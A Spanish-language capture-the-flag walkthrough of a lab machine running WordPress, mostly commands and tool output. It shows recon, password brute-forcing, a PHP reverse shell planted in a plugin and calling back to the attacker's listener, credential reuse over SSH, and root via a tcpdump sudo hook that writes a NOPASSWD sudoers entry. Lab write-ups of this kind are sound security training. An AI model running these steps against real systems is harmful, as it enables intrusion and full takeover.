Primer escaneo, puerto SSH y HTTP abiertos:


	root@kali:~# nmap -A 172.31.255.113
	Starting Nmap 7.70SVN ( https://nmap.org ) at 2019-03-11 20:45 CET
	Nmap scan report for 172.31.255.113
	Host is up (0.00045s latency).
	Not shown: 998 closed ports                                                                                                                                
	PORT   STATE SERVICE VERSION                                                                                                                               
	22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4 (Ubuntu Linux; protocol 2.0)                                                                                   
	80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))                                                                                                        
	|_http-generator: WordPress 4.9.8                                                                                                                          
	|_http-server-header: Apache/2.4.29 (Ubuntu)                                                                                                               
	|_http-title: Example site &#8211; Just another WordPress site                                                                                             
	MAC Address: 08:00:27:CC:54:C9 (Oracle VirtualBox virtual NIC)                                                                                             
	Device type: general purpose                                                                                                                               
	Running: Linux 3.X|4.X                                                                                                                                     
	OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
	OS details: Linux 3.2 - 4.9
	Network Distance: 1 hop
	Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

	TRACEROUTE
	HOP RTT     ADDRESS
	1   0.46 ms 172.31.255.113

	OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
	Nmap done: 1 IP address (1 host up) scanned in 9.01 seconds


	root@kali:~# nmap -p- 172.31.255.113
	Starting Nmap 7.70SVN ( https://nmap.org ) at 2019-03-11 20:46 CET
	Nmap scan report for 172.31.255.113
	Host is up (0.00022s latency).
	Not shown: 65533 closed ports
	PORT   STATE SERVICE
	22/tcp open  ssh
	80/tcp open  http
	MAC Address: 08:00:27:CC:54:C9 (Oracle VirtualBox virtual NIC)

	Nmap done: 1 IP address (1 host up) scanned in 5.07 seconds


Detectamos un wordpress:

	root@kali:~# wpscan --url http://172.31.255.113
	_______________________________________________________________
		__          _______   _____
		\ \        / /  __ \ / ____|
		 \ \  /\  / /| |__) | (___   ___  __ _ _ __ ®
		  \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \
		   \  /\  /  | |     ____) | (__| (_| | | | |
		    \/  \/   |_|    |_____/ \___|\__,_|_| |_|

		WordPress Security Scanner by the WPScan Team
		               Version 3.4.0
		  Sponsored by Sucuri - https://sucuri.net
	      @_WPScan_, @ethicalhack3r, @erwan_lr, @_FireFart_
	_______________________________________________________________

	[i] It seems like you have not updated the database for some time.
	[?] Do you want to update now? [Y]es [N]o, default: [N]
	[+] URL: http://172.31.255.113/
	[+] Started: Mon Mar 11 20:46:36 2019

	Interesting Finding(s):

	[+] http://172.31.255.113/
	 | Interesting Entry: Server: Apache/2.4.29 (Ubuntu)
	 | Found By: Headers (Passive Detection)
	 | Confidence: 100%

	[+] http://172.31.255.113/xmlrpc.php
	 | Found By: Direct Access (Aggressive Detection)
	 | Confidence: 100%
	 | References:
	 |  - http://codex.wordpress.org/XML-RPC_Pingback_API
	 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_ghost_scanner
	 |  - https://www.rapid7.com/db/modules/auxiliary/dos/http/wordpress_xmlrpc_dos
	 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_xmlrpc_login
	 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_pingback_access

	[+] http://172.31.255.113/readme.html
	 | Found By: Direct Access (Aggressive Detection)
	 | Confidence: 100%

	[+] Upload directory has listing enabled: http://172.31.255.113/wp-content/uploads/
	 | Found By: Direct Access (Aggressive Detection)
	 | Confidence: 100%

	[+] WordPress version 4.9.8 identified (Insecure, released on 2018-08-02).
	 | Detected By: Rss Generator (Passive Detection)
	 |  - http://172.31.255.113/index.php/feed/, <generator>https://wordpress.org/?v=4.9.8</generator>
	 |  - http://172.31.255.113/index.php/comments/feed/, <generator>https://wordpress.org/?v=4.9.8</generator>
	 |
	 | [!] 7 vulnerabilities identified:
	 |
	 | [!] Title: WordPress <= 5.0 - Authenticated File Delete
	 |     Fixed in: 4.9.9
	 |     References:
	 |      - https://wpvulndb.com/vulnerabilities/9169
	 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2018-20147
	 |      - https://wordpress.org/news/2018/12/wordpress-5-0-1-security-release/
	 |
	 | [!] Title: WordPress <= 5.0 - Authenticated Post Type Bypass
	 |     Fixed in: 4.9.9
	 |     References:
	 |      - https://wpvulndb.com/vulnerabilities/9170
	 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2018-20152
	 |      - https://wordpress.org/news/2018/12/wordpress-5-0-1-security-release/
	 |      - https://blog.ripstech.com/2018/wordpress-post-type-privilege-escalation/
	 |
	 | [!] Title: WordPress <= 5.0 - PHP Object Injection via Meta Data
	 |     Fixed in: 4.9.9
	 |     References:
	 |      - https://wpvulndb.com/vulnerabilities/9171
	 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2018-20148
	 |      - https://wordpress.org/news/2018/12/wordpress-5-0-1-security-release/
	 |
	 | [!] Title: WordPress <= 5.0 - Authenticated Cross-Site Scripting (XSS)
	 |     Fixed in: 4.9.9
	 |     References:
	 |      - https://wpvulndb.com/vulnerabilities/9172
	 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2018-20153
	 |      - https://wordpress.org/news/2018/12/wordpress-5-0-1-security-release/
	 |
	 | [!] Title: WordPress <= 5.0 - Cross-Site Scripting (XSS) that could affect plugins
	 |     Fixed in: 4.9.9
	 |     References:
	 |      - https://wpvulndb.com/vulnerabilities/9173
	 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2018-20150
	 |      - https://wordpress.org/news/2018/12/wordpress-5-0-1-security-release/
	 |      - https://github.com/WordPress/WordPress/commit/fb3c6ea0618fcb9a51d4f2c1940e9efcd4a2d460
	 |
	 | [!] Title: WordPress <= 5.0 - User Activation Screen Search Engine Indexing
	 |     Fixed in: 4.9.9
	 |     References:
	 |      - https://wpvulndb.com/vulnerabilities/9174
	 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2018-20151
	 |      - https://wordpress.org/news/2018/12/wordpress-5-0-1-security-release/
	 |
	 | [!] Title: WordPress <= 5.0 - File Upload to XSS on Apache Web Servers
	 |     Fixed in: 4.9.9
	 |     References:
	 |      - https://wpvulndb.com/vulnerabilities/9175
	 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2018-20149
	 |      - https://wordpress.org/news/2018/12/wordpress-5-0-1-security-release/
	 |      - https://github.com/WordPress/WordPress/commit/246a70bdbfac3bd45ff71c7941deef1bb206b19a

	[+] WordPress theme in use: twentyseventeen
	 | Location: http://172.31.255.113/wp-content/themes/twentyseventeen/
	 | Last Updated: 2019-02-21T00:00:00.000Z
	 | Readme: http://172.31.255.113/wp-content/themes/twentyseventeen/README.txt
	 | [!] The version is out of date, the latest version is 2.1
	 | Style URL: http://172.31.255.113/wp-content/themes/twentyseventeen/style.css?ver=4.9.8
	 | Style Name: Twenty Seventeen
	 | Style URI: https://wordpress.org/themes/twentyseventeen/
	 | Description: Twenty Seventeen brings your site to life with header video and immersive featured images. With a fo...
	 | Author: the WordPress team
	 | Author URI: https://wordpress.org/
	 |
	 | Detected By: Css Style (Passive Detection)
	 |
	 | Version: 1.7 (80% confidence)
	 | Detected By: Style (Passive Detection)
	 |  - http://172.31.255.113/wp-content/themes/twentyseventeen/style.css?ver=4.9.8, Match: 'Version: 1.7'

	[+] Enumerating All Plugins

	[i] No plugins Found.

	[+] Enumerating Config Backups
	 Checking Config Backups - Time: 00:00:00 <==============================================================================> (21 / 21) 100.00% Time: 00:00:00

	[i] No Config Backups Found.

	[+] Finished: Mon Mar 11 20:46:38 2019
	[+] Requests Done: 52
	[+] Cached Requests: 4
	[+] Data Sent: 9.872 KB
	[+] Data Received: 304.06 KB
	[+] Memory used: 69.574 MB
	[+] Elapsed time: 00:00:02


Si enumeramos los usuarios:


	[+] Enumerating Users
	 Brute Forcing Author IDs - Time: 00:00:00 <=============================================================================> (10 / 10) 100.00% Time: 00:00:00

	[i] User(s) Identified:

	[+] webdeveloper
	 | Detected By: Rss Generator (Passive Detection)
	 | Confirmed By:
	 |  Author Id Brute Forcing - Author Pattern (Aggressive Detection)
	 |  Login Error Messages (Aggressive Detection)


Probamos bruteforce:

	echo webdeveloper > /tmp/user.txt
	wpscan -P /usr/share/wordlists/rockyou.txt -U /tmp/user.txt --url http://172.31.255.113


Escanemos con nikto:

	root@kali:~# nikto -C all --host 172.31.255.113
	- Nikto v2.1.6
	---------------------------------------------------------------------------
	+ Target IP:          172.31.255.113
	+ Target Hostname:    172.31.255.113
	+ Target Port:        80
	+ Start Time:         2019-03-11 20:54:30 (GMT1)
	---------------------------------------------------------------------------
	+ Server: Apache/2.4.29 (Ubuntu)
	+ The anti-clickjacking X-Frame-Options header is not present.
	+ The X-XSS-Protection header is not defined. This header can hint to the user agent to protect against some forms of XSS
	+ Uncommon header 'link' found, with contents: </index.php/wp-json/>; rel="https://api.w.org/"
	+ The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type
	+ Web Server returns a valid response with junk HTTP methods, this may cause false positives.
	+ DEBUG HTTP verb may show server debugging information. See http://msdn.microsoft.com/en-us/library/e8z01xdh%28VS.80%29.aspx for details.
	+ Server leaks inodes via ETags, header found with file /icons/README, fields: 0x13f4 0x438c034968a80 
	+ OSVDB-3233: /icons/README: Apache default file found.
	+ /wp-content/plugins/akismet/readme.txt: The WordPress Akismet plugin 'Tested up to' version usually matches the WordPress version
	+ /wp-links-opml.php: This WordPress script reveals the installed version.
	+ OSVDB-3092: /license.txt: License file found may identify site software.
	+ Cookie wordpress_test_cookie created without the httponly flag
	+ OSVDB-3268: /wp-content/uploads/: Directory indexing found.
	+ /wp-content/uploads/: Wordpress uploads directory is browsable. This may reveal sensitive information
	+ /wp-login.php: Wordpress login found
	+ 26165 requests: 0 error(s) and 15 item(s) reported on remote host
	+ End Time:           2019-03-11 20:55:51 (GMT1) (81 seconds)


	http://172.31.255.113/
	http://172.31.255.113/wp-content/
	http://172.31.255.113/wp-login.php
	http://172.31.255.113/wp-content/themes/
	http://172.31.255.113/index.php/comments/
	http://172.31.255.113/index.php/wp-json/oembed/
	┏ (200) (   29B)  http://172.31.255.113/wp-includes/ms-files.php
	┗ Multisite support not enabled
	┏ (500) (    6B)  http://172.31.255.113/wp-includes/theme-compat/embed-content.php
	┗ <div
	┏ (500) (   52B)  http://172.31.255.113/wp-includes/theme-compat/embed-404.php
	┗ <div class="wp-embed"> <p class="wp-embed-heading">
	┏ (500) (   22B)  http://172.31.255.113/wp-includes/theme-compat/header-embed.php
	┗ <!DOCTYPE html> <html
	┏ (200) (346KiB)  http://172.31.255.113/wp-includes/js/tinymce/wp-tinymce.php
	┗ // 4.8.0 (2018-06-27) !function(){"use strict";var e,t,n,r,o,i,a,u,s,c,l,f,d,m
	[+] Starting dirsearch


	[20:57:41] 301 -    0B  - /index.php  ->  http://172.31.255.113/                                                  
	[20:57:42] 200 -   19KB - /license.txt
	[20:57:44] 200 -    7KB - /readme.html
	[20:57:44] 403 -  303B  - /server-status/
	[20:57:44] 403 -  302B  - /server-status
	[20:57:47] 302 -    0B  - /wp-admin/  ->  /wp-login.php?redirect_to=http%3A%2F%2F172.31.255.113%2Fwp-admin%2F&reauth=1
	[20:57:47] 301 -  319B  - /wp-admin  ->  http://172.31.255.113/wp-admin/
	[20:57:47] 200 -    0B  - /wp-config.php
	[20:57:47] 200 -   69B  - /wp-content/plugins/akismet/akismet.php
	[20:57:47] 500 -    3KB - /wp-admin/setup-config.php                          
	[20:57:47] 301 -  322B  - /wp-includes  ->  http://172.31.255.113/wp-includes/
	[20:57:47] 200 -  968B  - /wp-content/uploads/
	[20:57:47] 200 -   40KB - /wp-includes/
	[20:57:47] 200 - 1020B  - /wp-admin/install.php
	[20:57:47] 200 -    0B  - /wp-content/
	[20:57:47] 500 -    0B  - /wp-includes/rss-functions.php
	[20:57:47] 301 -  321B  - /wp-content  ->  http://172.31.255.113/wp-content/
	[20:57:47] 200 -    2KB - /wp-login.php
	[20:57:47] 405 -   42B  - /xmlrpc.php                        

Encontramos un directorio que nos llama la atención:

	/ipdata/ (Status: 200)


Si accedemos a este encontramos un fichero .pcap:

	http://172.31.255.113/ipdata/
	Index of /ipdata
	￼	Name	Last modified	Size	Description
	￼	Parent Directory	 	-	 
	￼	analyze.cap	2018-10-30 09:14	2.8M	 
	Apache/2.4.29 (Ubuntu) Server at 172.31.255.113 Port 80

Encontramos el usuario y password aplicando un filtro por el usuario webdeveloper y marcando la opción packet details:

	Form item: "log" = "webdeveloper"
	Form item: "pwd" = "Te5eQg&4sBS!Yr$)wf%(DcAd"

Descargamos la siguiente reverse shell:

	wget http://pentestmonkey.net/tools/php-reverse-shell/php-reverse-shell-1.0.tar.gz -O /tmp/php-reverse-shell-1.0.tar.gz
	/tmp/php-reverse-shell-1.0/php-reverse-shell.php

Editamos la shell y indicamos la IP de nuestro kali y el puerto 8085:

	$ip = '172.31.255.129';  // CHANGE THIS
	$port = 8085;       // CHANGE THIS

Levantamos un servidor de netcat en la maquina Kali para que escuche por este puerto:

	root@kali# nc -vlp 8085
	listening on [any] 8085 ...

Ahora ya podemos acceder al worpdress admin:

	http://172.31.255.113/wp-admin/

No podemos subir la shell editando el tema de wordpress, ya que nos aparece el siguiente error al intentar guardar el archivo php:

	Unable to communicate back with site to check for fatal errors, so the PHP change was reverted. You will need to upload your PHP file change by some other means, such as by using SFTP.

Asi que editaremos la pagina php del plugin de hello dolly, primeramente intentaremos acceder al plugin via web:

	http://172.31.255.113/wp-content/plugins/hello-dolly/hello.php

En caso de que no aparezca nada lo habilitaremos desde la sección de plugins y lo volveremos a deshabilitar. El siguiente paso es editarlo:

	Plugins > Editor > Hello Dolly

Ahora volvemos acceder via web:

	http://172.31.255.113/wp-content/plugins/hello-dolly/hello.php

Y tendremos una shell en nuestro servidor de netcat:

	root@kali:~# nc -vlp 8085
	listening on [any] 8085 ...                                                                                                                                
		                                                                                                                                                   
		                                                                                                                                                   
	172.31.255.113: inverse host lookup failed: Unknown host                                                                                                   
	connect to [172.31.255.129] from (UNKNOWN) [172.31.255.113] 41238                                                                                          
	Linux webdeveloper 4.15.0-38-generic #41-Ubuntu SMP Wed Oct 10 10:59:38 UTC 2018 x86_64 x86_64 x86_64 GNU/Linux                                            
	 18:35:38 up  3:53,  0 users,  load average: 0.00, 0.00, 0.01                                                                                              
	USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT                                                                                        
	uid=33(www-data) gid=33(www-data) groups=33(www-data)                                                                                                      
	/bin/sh: 0: can't access tty; job control turned off                                                                                                       
	$ $ $                                                                                                                                                      

Abrimos una shell con python:

	python3 -c 'import pty;pty.spawn("/bin/bash")'


A nivel de cron los permisos son correctos y no podemos añadir ningun script:

	$ ls -liath /etc/cron.d 
	total 24K
	393217 drwxr-xr-x 95 root root 4.0K Mar 24 17:29 ..
	393240 drwxr-xr-x  2 root root 4.0K Oct 30 07:29 .
	394317 -rw-r--r--  1 root root  190 Jul 25  2018 popularity-contest
	394316 -rw-r--r--  1 root root  589 Jun 26  2018 mdadm
	396357 -rw-r--r--  1 root root  712 Jan 17  2018 php
	394315 -rw-r--r--  1 root root  102 Nov 16  2017 .placeholder

	www-data@webdeveloper:/var/www/html$ cat /etc/crontab 
	# /etc/crontab: system-wide crontab
	# Unlike any other crontab you don't have to run the `crontab'
	# command to install the new version when you edit this file
	# and files in /etc/cron.d. These files also have username fields,
	# that none of the other crontabs do.

	SHELL=/bin/sh
	PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

	# m h dom mon dow user  command
	17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
	25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
	47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
	52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
	#

A nivel de permisos de SUID no encontramos nada:

	find / -perm -u=s -type f 2>/dev/null
	$ find / -perm -u=s -type f 2>/dev/null | grep -v 'snap' | more
	/bin/su
	/bin/mount
	/bin/fusermount
	/bin/ntfs-3g
	/bin/umount
	/bin/ping
	/usr/lib/openssh/ssh-keysign
	/usr/lib/dbus-1.0/dbus-daemon-launch-helper
	/usr/lib/eject/dmcrypt-get-device
	/usr/lib/x86_64-linux-gnu/lxc/lxc-user-nic
	/usr/lib/policykit-1/polkit-agent-helper-1
	/usr/bin/sudo
	/usr/bin/pkexec
	/usr/bin/chfn
	/usr/bin/chsh
	/usr/bin/gpasswd
	/usr/bin/passwd
	/usr/bin/newgidmap
	/usr/bin/newuidmap
	/usr/bin/newgrp
	/usr/bin/at
	/usr/bin/traceroute6.iputils

Buscamos procesos ejecutandose como root:

	www-data@webdeveloper:/var/www/html$ ps aux | grep root
	root         1  0.0  0.6 225424  6404 ?        Ss   14:42   0:04 /lib/systemd/systemd --system --deserialize 35
	root         2  0.0  0.0      0     0 ?        S    14:42   0:00 [kthreadd]
	root         4  0.0  0.0      0     0 ?        I<   14:42   0:00 [kworker/0:0H]
	root         6  0.0  0.0      0     0 ?        I<   14:42   0:00 [mm_percpu_wq]
	root         7  0.1  0.0      0     0 ?        S    14:42   0:17 [ksoftirqd/0]
	root         8  0.0  0.0      0     0 ?        I    14:42   0:14 [rcu_sched]
	root         9  0.0  0.0      0     0 ?        I    14:42   0:00 [rcu_bh]
	root        10  0.0  0.0      0     0 ?        S    14:42   0:00 [migration/0]
	root        11  0.0  0.0      0     0 ?        S    14:42   0:00 [watchdog/0]
	root        12  0.0  0.0      0     0 ?        S    14:42   0:00 [cpuhp/0]
	root        13  0.0  0.0      0     0 ?        S    14:42   0:00 [kdevtmpfs]
	root        14  0.0  0.0      0     0 ?        I<   14:42   0:00 [netns]
	root        15  0.0  0.0      0     0 ?        S    14:42   0:00 [rcu_tasks_kthre]
	root        16  0.0  0.0      0     0 ?        S    14:42   0:00 [kauditd]
	root        17  0.0  0.0      0     0 ?        S    14:42   0:00 [khungtaskd]
	root        18  0.0  0.0      0     0 ?        S    14:42   0:00 [oom_reaper]
	root        19  0.0  0.0      0     0 ?        I<   14:42   0:00 [writeback]
	root        20  0.0  0.0      0     0 ?        S    14:42   0:00 [kcompactd0]
	root        21  0.0  0.0      0     0 ?        SN   14:42   0:00 [ksmd]
	root        22  0.0  0.0      0     0 ?        SN   14:42   0:00 [khugepaged]
	root        23  0.0  0.0      0     0 ?        I<   14:42   0:00 [crypto]
	root        24  0.0  0.0      0     0 ?        I<   14:42   0:00 [kintegrityd]
	root        25  0.0  0.0      0     0 ?        I<   14:42   0:00 [kblockd]
	root        26  0.0  0.0      0     0 ?        I<   14:42   0:00 [ata_sff]
	root        27  0.0  0.0      0     0 ?        I<   14:42   0:00 [md]
	root        28  0.0  0.0      0     0 ?        I<   14:42   0:00 [edac-poller]
	root        29  0.0  0.0      0     0 ?        I<   14:42   0:00 [devfreq_wq]
	root        30  0.0  0.0      0     0 ?        I<   14:42   0:00 [watchdogd]
	root        32  0.0  0.0      0     0 ?        I    14:42   0:05 [kworker/0:1]
	root        34  0.0  0.0      0     0 ?        S    14:42   0:03 [kswapd0]
	root        35  0.0  0.0      0     0 ?        S    14:42   0:00 [ecryptfs-kthrea]
	root        77  0.0  0.0      0     0 ?        I<   14:42   0:00 [kthrotld]
	root        78  0.0  0.0      0     0 ?        I<   14:42   0:00 [acpi_thermal_pm]
	root        79  0.0  0.0      0     0 ?        S    14:42   0:00 [scsi_eh_0]
	root        80  0.0  0.0      0     0 ?        I<   14:42   0:00 [scsi_tmf_0]
	root        81  0.0  0.0      0     0 ?        S    14:42   0:00 [scsi_eh_1]
	root        82  0.0  0.0      0     0 ?        I<   14:42   0:00 [scsi_tmf_1]
	root        88  0.0  0.0      0     0 ?        I<   14:42   0:00 [ipv6_addrconf]
	root        97  0.0  0.0      0     0 ?        I<   14:42   0:00 [kstrp]
	root       114  0.0  0.0      0     0 ?        I<   14:42   0:00 [charger_manager]
	root       178  0.0  0.0      0     0 ?        I<   14:42   0:02 [kworker/0:1H]
	root       192  0.0  0.0      0     0 ?        S    14:42   0:00 [scsi_eh_2]
	root       193  0.0  0.0      0     0 ?        I<   14:42   0:00 [scsi_tmf_2]
	root       263  0.0  0.0      0     0 ?        I<   14:42   0:00 [raid5wq]
	root       312  0.0  0.0      0     0 ?        S    14:42   0:01 [jbd2/sda2-8]
	root       313  0.0  0.0      0     0 ?        I<   14:42   0:00 [ext4-rsv-conver]
	root       383  0.0  0.0      0     0 ?        I<   14:42   0:00 [iscsi_eh]
	root       388  0.0  0.0 105904   184 ?        Ss   14:42   0:00 /sbin/lvmetad -f
	root       389  0.0  0.0      0     0 ?        I<   14:42   0:00 [ib-comp-wq]
	root       390  0.0  0.0      0     0 ?        I<   14:42   0:00 [ib_mcast]
	root       391  0.0  0.0      0     0 ?        I<   14:42   0:00 [ib_nl_sa_wq]
	root       392  0.0  0.0      0     0 ?        I<   14:42   0:00 [rdma_cm]
	root       436  0.0  0.0      0     0 ?        S<   14:42   0:00 [loop1]
	root       501  0.0  0.0      0     0 ?        I<   14:42   0:00 [iprt-VBoxWQueue]
	root       513  0.0  0.0      0     0 ?        I<   14:42   0:00 [ttm_swap]
	root       692  0.0  0.1 629972  1336 ?        Ssl  14:42   0:01 /usr/bin/lxcfs /var/lib/lxcfs/
	root       695  0.0  0.1  62132  1744 ?        Ss   14:42   0:00 /lib/systemd/systemd-logind
	root       698  0.0  0.5 169144  5632 ?        Ssl  14:42   0:00 /usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers
	root       751  0.0  0.1  30028  1508 ?        Ss   14:42   0:00 /usr/sbin/cron -f
	root       782  0.0  0.0 286248   700 ?        Ssl  14:42   0:00 /usr/lib/accountsservice/accounts-daemon
	root       819  0.0  0.0  14888   668 tty1     Ss+  14:42   0:00 /sbin/agetty -o -p -- \u --noclear tty1 linux
	root       870  0.0  0.5 483448  5416 ?        Ss   14:42   0:01 /usr/sbin/apache2 -k start
	root      1420  0.0  0.0      0     0 ?        S<   14:42   0:00 [loop3]
	root      6596  0.0  0.0      0     0 ?        S<   17:28   0:00 [loop2]
	root      7572  0.0  1.5 621916 16032 ?        Ssl  17:28   0:00 /usr/lib/snapd/snapd
	root      8191  0.0  0.2  72296  2148 ?        Ss   14:46   0:00 /usr/sbin/sshd -D
	root      8472  0.0  0.7  78440  7532 ?        S<s  14:46   0:00 /lib/systemd/systemd-journald
	root      9885  0.0  0.1 288876  1472 ?        Ssl  14:47   0:00 /usr/lib/policykit-1/polkitd --no-debug
	root     19496  0.0  0.0      0     0 ?        I    18:25   0:00 [kworker/u2:1]
	root     19563  0.0  0.0      0     0 ?        I    18:37   0:00 [kworker/u2:2]
	root     19667  0.0  0.0      0     0 ?        I    18:41   0:00 [kworker/0:0]
	root     19682  0.0  0.0      0     0 ?        I    18:44   0:00 [kworker/u2:0]
	www-data 19712  0.0  0.1  11464  1040 pts/0    S+   18:49   0:00 grep root
	root     21717  0.0  0.2  45228  2836 ?        Ss   14:45   0:00 /lib/systemd/systemd-udevd


Parece que se estan ejecutando containers:

	root       692  0.0  0.1 629972  1336 ?        Ssl  14:42   0:01 /usr/bin/lxcfs /var/lib/lxcfs/


Encontramos las credenciales a la BDD dentro del fichero wp-config.php:

	/var/www/html/wp-config.php

	/** MySQL database username */
	define('DB_USER', 'webdeveloper');
		
	/** MySQL database password */
	define('DB_PASSWORD', 'MasterOfTheUniverse');
		
	/** MySQL hostname */
	define('DB_HOST', 'localhost');

Con estas mismas credenciales podemos acceder via ssh con el usuario webdeveloper:

	$ ssh webdeveloper@172.31.255.113
	webdeveloper@172.31.255.113's password: 
	Welcome to Ubuntu 18.04.1 LTS (GNU/Linux 4.15.0-38-generic x86_64)

	 * Documentation:  https://help.ubuntu.com
	 * Management:     https://landscape.canonical.com
	 * Support:        https://ubuntu.com/advantage

	  System information as of Sun Mar 24 18:54:56 UTC 2019

	  System load:  0.0                Processes:           101
	  Usage of /:   24.2% of 19.56GB   Users logged in:     0
	  Memory usage: 48%                IP address for eth0: 172.31.255.113
	  Swap usage:   6%

	 * Security certifications for Ubuntu!
	   We now have FIPS, STIG, CC and a CIS Benchmark.

	   - http://bit.ly/Security_Certification

	 * Want to make a highly secure kiosk, smart display or touchscreen?
	   Here's a step-by-step tutorial for a rainy weekend, or a startup.

	   - https://bit.ly/secure-kiosk


	102 packages can be updated.
	0 updates are security updates.


	*** System restart required ***
	Last login: Tue Oct 30 09:25:27 2018 from 192.168.1.114
	webdeveloper@webdeveloper:~$ 

Intentamos de escalar con sudo:

	webdeveloper@webdeveloper:~$ sudo su
	[sudo] password for webdeveloper: 
	Sorry, user webdeveloper is not allowed to execute '/bin/su' as root on webdeveloper.

A nivel de sudo podemos ejecutar tcpdump:

	webdeveloper@webdeveloper:~$ sudo -l
	[sudo] password for webdeveloper: 
	Matching Defaults entries for webdeveloper on webdeveloper:
	    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

	User webdeveloper may run the following commands on webdeveloper:
	    (root) /usr/sbin/tcpdump

Probamos de escalar con tpcdump, es importante que la interfaz que indicamos con "-i" se este cursando trafico:

	COMMAND='id'
	TF=$(mktemp)
	echo "$COMMAND" > $TF
	chmod +x $TF
	sudo tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z $TF
	webdeveloper@webdeveloper:/var/log$ sudo tcpdump -ln -i eth0 -w /dev/null -W 1 -G 1 -z $TF
	tcpdump: listening on eth0, link-type EN10MB (Ethernet), capture size 262144 bytes
	Maximum file limit reached: 1
	1 packet captured
	10 packets received by filter
	0 packets dropped by kernel
	webdeveloper@webdeveloper:/var/log$ uid=0(root) gid=0(root) groups=0(root)

Ahora vamos a darle permisos totales de sudo al usuario webdeveloper:

	echo 'echo "webdeveloper ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/webdeveloper' > $TF
	echo 'chmod 0440 /etc/sudoers.d/webdeveloper' >> $TF
 
	sudo tcpdump -ln -i eth0 -w /dev/null -W 1 -G 1 -z $TF


Ahora realizamos un sudo su y ya tenemos acceso como root:

	webdeveloper@webdeveloper:~$ sudo su
	root@webdeveloper:/home/webdeveloper# id
	uid=0(root) gid=0(root) groups=0(root)
	root@webdeveloper:/home/webdeveloper# cat /root/flag.txt
	Congratulations here is youre flag:
	cba045a5a4f26f1cd8d7be9a5c2b1b34f6c5d290
	root@webdeveloper:/home/webdeveloper# 
